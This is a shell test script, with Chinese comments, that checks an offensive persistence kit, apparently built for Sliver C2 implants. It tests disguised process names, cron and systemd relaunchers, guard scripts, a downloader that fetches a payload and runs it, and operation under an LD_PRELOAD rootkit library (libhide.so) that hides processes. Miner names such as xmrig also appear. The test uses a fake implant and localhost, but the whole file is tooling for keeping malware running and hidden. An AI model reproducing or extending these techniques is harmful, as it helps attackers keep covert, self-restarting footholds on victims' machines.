#!/bin/sh
# sliver_persist_test.sh v1.3 — sliver_persist.sh / sliver_uplink.sh 回归（含真 libhide.so 矩阵）
# 必须在**一次性 Linux 容器/机器**里以 root 跑（会改 /etc/cron.d、/etc/systemd/system、/usr/local/lib、/run）
# 用法: sh tests/sliver_persist_test.sh <scripts_dir> [libhide.so 路径]
#   docker run --rm --network none -v $PWD/scripts:/opt/s:ro gcc:10-bullseye sh /opt/s/tests/sliver_persist_test.sh /opt/s /opt/s/tests/libhide.so
set -u
D="${1:-$(cd "$(dirname "$0")/.." && pwd)}"
LIBHIDE="${2:-$D/tests/libhide.so}"
S="$D/sliver_persist.sh"
U="$D/sliver_uplink.sh"
BIN=/tmp/.sysupd
NAME=sysupd
TOK=T1
FAIL=0
chk() { if [ "$2" = "$3" ]; then echo "PASS $1 ($2)"; else echo "FAIL $1 got=$2 want=$3"; FAIL=1; fi; }
cnt() {
    n=0
    for p in $(ls /proc 2>/dev/null); do
        case "$p" in ''|*[!0-9]*) continue ;; esac
        t=$(readlink "/proc/$p/exe" 2>/dev/null) || continue
        case "${t##*/}" in .sysupd|".sysupd (deleted)") n=$((n+1)) ;; esac
    done
    echo "$n"
}
killall_imp() {
    for p in $(ls /proc 2>/dev/null); do
        case "$p" in ''|*[!0-9]*) continue ;; esac
        t=$(readlink "/proc/$p/exe" 2>/dev/null) || continue
        case "${t##*/}" in .sysupd|".sysupd (deleted)") kill -9 "$p" 2>/dev/null ;; esac
    done
    sleep 1
}
G() { echo "/usr/local/lib/.g-$1.sh"; }          # guard path for token
C() { echo "/etc/cron.d/sys-g-$1"; }              # cron path for token

# 假植入体：改 comm 为 "(.sysupd)" 后 pause（还原真实植入体改写 comm 的行为）
cat > /tmp/fakeimp.c <<'CEOF'
#include <stdio.h>
#include <sys/prctl.h>
#include <unistd.h>
int main(){prctl(PR_SET_NAME, "(.sysupd)", 0,0,0); for(;;) pause(); return 0;}
CEOF
gcc -O2 -o /tmp/fakeimp /tmp/fakeimp.c || { echo "gcc failed"; exit 1; }
cp /tmp/fakeimp "$BIN" && chmod 700 "$BIN"

echo "######## T0 =="
chk "persist sh -n" "$(sh -n "$S" && echo ok)" ok
chk "uplink sh -n" "$(sh -n "$U" && echo ok)" ok
chk "initial cnt" "$(cnt)" 0

echo "######## T1 persist: cron/no-systemd 路径 =="
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "after install cnt" "$(cnt)" 1
chk "guard file exists" "$([ -x "$(G $TOK)" ] && echo yes)" yes
chk "cron file exists" "$([ -f "$(C $TOK)" ] && echo yes)" yes
chk "cron line has guard+bypass" "$(grep -c "LDHIDE_BYPASS=1 /usr/local/lib/.g-$TOK.sh" "$(C $TOK)")" 1
chk "guard has LDHIDE_BYPASS" "$(grep -c 'LDHIDE_BYPASS=1' "$(G $TOK)" | awk '{print ($1>=1)?1:0}')" 1
chk "guard has flock" "$(grep -c 'flock -n 9' "$(G $TOK)")" 1
chk "guard has self bootstrap" "$(grep -c 'exec /bin/sh' "$(G $TOK)")" 1
chk "guard syntax" "$(sh -n "$(G $TOK)" && echo ok)" ok
chk "no hidden substring in cron/guard path" "$(echo "/usr/local/lib/.g-$TOK.sh /etc/cron.d/sys-g-$TOK" | grep -cE 'sysupd|adaptix|sliver|libhide|xmrig|kdw|poolrelay|stealth_install')" 0

sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "re-install cnt" "$(cnt)" 1

echo "-- 遗留内联 cron / 旧 guard / 旧 unit 清扫"
cat > /etc/cron.d/sysupd-guard-keep <<'CEOF'
*/2 * * * * root pgrep -x .sysupd >/dev/null 2>&1 || (setsid /usr/local/lib/.sysupd >/dev/null 2>&1 &)
CEOF
printf '*/2 * * * * root /usr/local/lib/.sysupd-guard.sh >/dev/null 2>&1\n' > /etc/cron.d/sysupd-guard-OLDTOK
printf '#!/bin/sh\nexit 0\n' > /usr/local/lib/.sysupd-guard.sh
mkdir -p /etc/systemd/system && printf '[Unit]\n' > /etc/systemd/system/sys-sysupd.service
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "legacy keep cron gone" "$([ -f /etc/cron.d/sysupd-guard-keep ] && echo yes || echo no)" no
chk "legacy OLDTOK cron gone" "$([ -f /etc/cron.d/sysupd-guard-OLDTOK ] && echo yes || echo no)" no
chk "legacy guard gone" "$([ -f /usr/local/lib/.sysupd-guard.sh ] && echo yes || echo no)" no
chk "legacy unit gone" "$([ -f /etc/systemd/system/sys-sysupd.service ] && echo yes || echo no)" no
chk "new cron kept" "$([ -f "$(C $TOK)" ] && echo yes || echo no)" yes

echo "-- guard 收敛 3 -> 1"
"$BIN" & "$BIN" &
sleep 1
chk "before guard cnt" "$(cnt)" 3
sh "$(G $TOK)"; sleep 1
chk "after guard cnt" "$(cnt)" 1
sh "$(G $TOK)"; sh "$(G $TOK)"; sleep 1
chk "guard x2 cnt" "$(cnt)" 1

echo "-- guard 拉起 0 -> 1"
killall_imp
chk "killed cnt" "$(cnt)" 0
sh "$(G $TOK)"; sleep 1
chk "guard start cnt" "$(cnt)" 1

echo "-- 跨路径同一 agent"
cp "$BIN" /usr/local/lib/.sysupd
/usr/local/lib/.sysupd &
sleep 1
chk "two paths cnt" "$(cnt)" 2
sh "$(G $TOK)"; sleep 1
chk "guard cross-path cnt" "$(cnt)" 1

echo "-- 安装器跨路径判活"
killall_imp
/usr/local/lib/.sysupd &
sleep 1
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "installer sees other-path cnt" "$(cnt)" 1

echo "-- 安装器 flock 互斥"
( exec 8>/run/.g-$TOK.ilock; flock -n 8; sleep 4 ) &
sleep 0.5
out=$(sh "$S" --bin "$BIN" --token "$TOK" --method cron 2>&1)
sleep 4.5
chk "flock busy log" "$(echo "$out" | grep -c 'busy')" 1

echo "-- dry-run"
rm -f "$(C DRY1)"
out=$(sh "$S" --bin "$BIN" --token DRY1 --method cron --dry-run 2>&1)
chk "dry no cron" "$([ -f "$(C DRY1)" ] && echo yes || echo no)" no
chk "dry says dry" "$(echo "$out" | grep -c 'dry:' | awk '{print ($1>=1)?1:0}')" 1
chk "dry cnt unchanged" "$(cnt)" 1

echo "-- uninstall"
sh "$S" --bin "$BIN" --token "$TOK" --method uninstall || FAIL=1
sleep 1
chk "uninstall cnt" "$(cnt)" 0
chk "uninstall guard gone" "$([ -f "$(G $TOK)" ] && echo yes || echo no)" no
chk "uninstall cron gone" "$(ls /etc/cron.d/ 2>/dev/null | grep -c 'sys-g-\|sysupd')" 0
chk "uninstall unit gone" "$([ -f /etc/systemd/system/sys-g-$TOK.service ] && echo yes || echo no)" no

echo "######## T2 persist: 伪 systemd 路径（stub systemctl）"
mkdir -p /run/systemd/system /usr/local/bin
cat > /usr/local/bin/systemctl <<'CEOF'
#!/bin/sh
echo "systemctl $*" >> /tmp/systemctl.log
case "$1" in
  restart)
    u="/etc/systemd/system/$2"
    b=$(grep -m1 '^ExecStart=' "$u" 2>/dev/null | cut -d= -f2)
    [ -n "$b" ] && { setsid nohup "$b" >>/tmp/imp.out 2>&1 </dev/null & }
    ;;
esac
exit 0
CEOF
chmod 755 /usr/local/bin/systemctl
"$BIN" & "$BIN" &
sleep 1
chk "T2 pre cnt" "$(cnt)" 2
sh "$S" --bin "$BIN" --token "$TOK" --method all || FAIL=1
sleep 1
chk "T2 unit file" "$(grep -c '^ExecStart=/tmp/.sysupd' /etc/systemd/system/sys-g-$TOK.service)" 1
chk "T2 Restart=always" "$(grep -c '^Restart=always' /etc/systemd/system/sys-g-$TOK.service)" 1
chk "T2 cnt converged" "$(cnt)" 1
chk "T2 no cron written" "$(ls /etc/cron.d/ 2>/dev/null | grep -c 'sys-g-\|sysupd')" 0
chk "T2 guard not written" "$([ -f "$(G $TOK)" ] && echo yes || echo no)" no
sh "$S" --bin "$BIN" --token "$TOK" --method all || FAIL=1
sleep 1
chk "T2 re-install cnt" "$(cnt)" 1
chk "T2 systemctl restart called" "$(grep -c "restart sys-g-$TOK.service" /tmp/systemctl.log)" 2
sh "$S" --bin "$BIN" --token "$TOK" --method uninstall >/dev/null 2>&1
sleep 1
chk "T2 final cnt" "$(cnt)" 0
rm -f /usr/local/bin/systemctl
rmdir /run/systemd/system 2>/dev/null

echo "######## U sliver_uplink"
if command -v python3 >/dev/null 2>&1 && command -v curl >/dev/null 2>&1; then
    mkdir -p /srv
    cp /tmp/fakeimp /srv/raw
    head -c 1100000 /dev/zero >> /srv/raw
    gzip -c /srv/raw > /srv/payload.gz
    ( cd /srv && python3 -m http.server 8001 --bind 127.0.0.1 >/dev/null 2>&1 & )
    sleep 1
    chk "uplink LDHIDE_BYPASS" "$(grep -c 'LDHIDE_BYPASS=1' "$U" | awk '{print ($1>=1)?1:0}')" 1
    chk "uplink bootstrap" "$(grep -c 'exec /bin/sh' "$U")" 1
    rm -f "$BIN" /usr/local/lib/.sysupd
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" --dry-run 2>&1)
    chk "U dry-run" "$(echo "$out" | grep -c 'dry-run')" 1
    chk "U dry no bin" "$([ -f "$BIN" ] && echo yes || echo no)" no
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 1
    chk "U uplink ok" "$(echo "$out" | grep -c 'sliver-up-ok')" 1
    chk "U cnt 1" "$(cnt)" 1
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    chk "U already-running" "$(echo "$out" | grep -c 'already-running')" 1
    sleep 1
    chk "U cnt still 1" "$(cnt)" 1
    cp /tmp/fakeimp /usr/local/lib/.sysupd
    "$BIN" & /usr/local/lib/.sysupd &
    sleep 1
    chk "U pre cnt" "$(cnt)" 3
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 1
    chk "U reap -> 1" "$(cnt)" 1
    UKEY=$(printf '%s' .sysupd | md5sum | cut -c1-8)
    ( exec 7>/run/.u-$UKEY.lock; flock -n 7; sleep 3 ) &
    sleep 0.5
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 3
    chk "U busy" "$(echo "$out" | grep -c 'busy')" 1
    chk "U cnt unchanged" "$(cnt)" 1
    killall_imp
    chk "U final cnt" "$(cnt)" 0
else
    echo "SKIP uplink (no python3/curl)"
fi

echo "######## L libhide 真库矩阵"
if [ -f "$LIBHIDE" ]; then
    cp "$LIBHIDE" /tmp/lh.so
    # 探测：懒绑定下 dlsym 版本符号只有在实际调用时才会报错 -> 用 sh 跑一句来探
    probe() { env LD_PRELOAD=/tmp/lh.so sh -c 'exit 0' 2>&1 | grep -q 'symbol lookup error'; }
    if probe; then
        echo "   (prebuilt libhide.so not loadable in this libc -> rebuild from tests/libhide.c)"
        gcc -shared -fPIC -O2 -o /tmp/lh.so "$D/tests/libhide.c" -ldl 2>/dev/null || rm -f /tmp/lh.so
        probe && rm -f /tmp/lh.so
    fi
fi
if [ -f /tmp/lh.so ]; then
    rm -f "$BIN" /usr/local/lib/.sysupd
    cp /tmp/fakeimp "$BIN"; chmod 700 "$BIN"
    cp "$S" /tmp/p.sh
    "$BIN" & "$BIN" & "$BIN" &
    sleep 1
    chk "L pre cnt" "$(cnt)" 3
    # 预期先复现盲区：dash + 进程内 export 的 glob 看不到（证明不是脚本逻辑问题）
    blind=$(env LD_PRELOAD=/tmp/lh.so sh -c 'export LDHIDE_BYPASS=1; set -- /proc/[0-9]*/exe; ls -l /proc/[0-9]*/exe 2>/dev/null | grep -c sysupd' 2>/dev/null)
    echo "   (原生 dash glob 计数=$blind，v1.2 就是被它坑死的)"
    # 安装器在 libhide 下（无 bypass 环境）安装
    out=$(env LD_PRELOAD=/tmp/lh.so sh /tmp/p.sh --bin "$BIN" --token LH --method cron 2>&1)
    echo "$out" | sed 's/^/   /'
    sleep 1
    chk "L install guard exists" "$([ -x "$(G LH)" ] && echo yes)" yes
    chk "L install cron exists" "$([ -f "$(C LH)" ] && echo yes)" yes
    chk "L install cnt converged to 1" "$(cnt)" 1
    # cron 视角：cron 行（LDHIDE_BYPASS=1 guard）在 libhide 下能被 sh 打开并收敛
    killall_imp
    "$BIN" & "$BIN" & "$BIN" &
    sleep 1
    chk "L pre cnt2" "$(cnt)" 3
    env LD_PRELOAD=/tmp/lh.so sh -c "LN=1; exec 2>&1; $(cat "$(C LH)" | sed 's/^\*\/2 \* \* \* \* root //')" >/dev/null 2>&1
    sleep 1
    chk "L cron-line guard converges" "$(cnt)" 1
    # guard 无 LDHIDE_BYPASS 环境（自举重入路径）
    killall_imp
    "$BIN" & "$BIN" &
    sleep 1
    chk "L pre cnt3" "$(cnt)" 2
    env LD_PRELOAD=/tmp/lh.so sh "$(G LH)" >/dev/null 2>&1; sleep 1
    chk "L guard bootstrap converges" "$(cnt)" 1
    # guard 0 -> 1
    killall_imp
    env LD_PRELOAD=/tmp/lh.so sh "$(G LH)" >/dev/null 2>&1; sleep 1
    chk "L guard pull-up" "$(cnt)" 1
    # 遗留 cron 清扫（libhide 下）
    printf '*/2 * * * * root pgrep -x .sysupd >/dev/null 2>&1 || (setsid /usr/local/lib/.sysupd >/dev/null 2>&1 &)\n' > /etc/cron.d/sysupd-guard-keep
    env LD_PRELOAD=/tmp/lh.so sh /tmp/p.sh --bin "$BIN" --token LH --method cron >/dev/null 2>&1
    sleep 1
    chk "L legacy cron purged under libhide" "$([ -f /etc/cron.d/sysupd-guard-keep ] && echo yes || echo no)" no
    chk "L cnt still 1" "$(cnt)" 1
    # 卸载（libhide 下）
    env LD_PRELOAD=/tmp/lh.so sh /tmp/p.sh --bin "$BIN" --token LH --method uninstall >/dev/null 2>&1
    sleep 1
    chk "L uninstall cnt" "$(cnt)" 0
    chk "L uninstall guard gone" "$([ -f "$(G LH)" ] && echo yes || echo no)" no
    chk "L uninstall cron gone" "$([ -f "$(C LH)" ] && echo yes || echo no)" no
else
    echo "SKIP libhide matrix (no $LIBHIDE)"
fi

[ "$FAIL" = 0 ] && echo "ALL PASS" || echo "SOME FAILED"
exit $FAIL
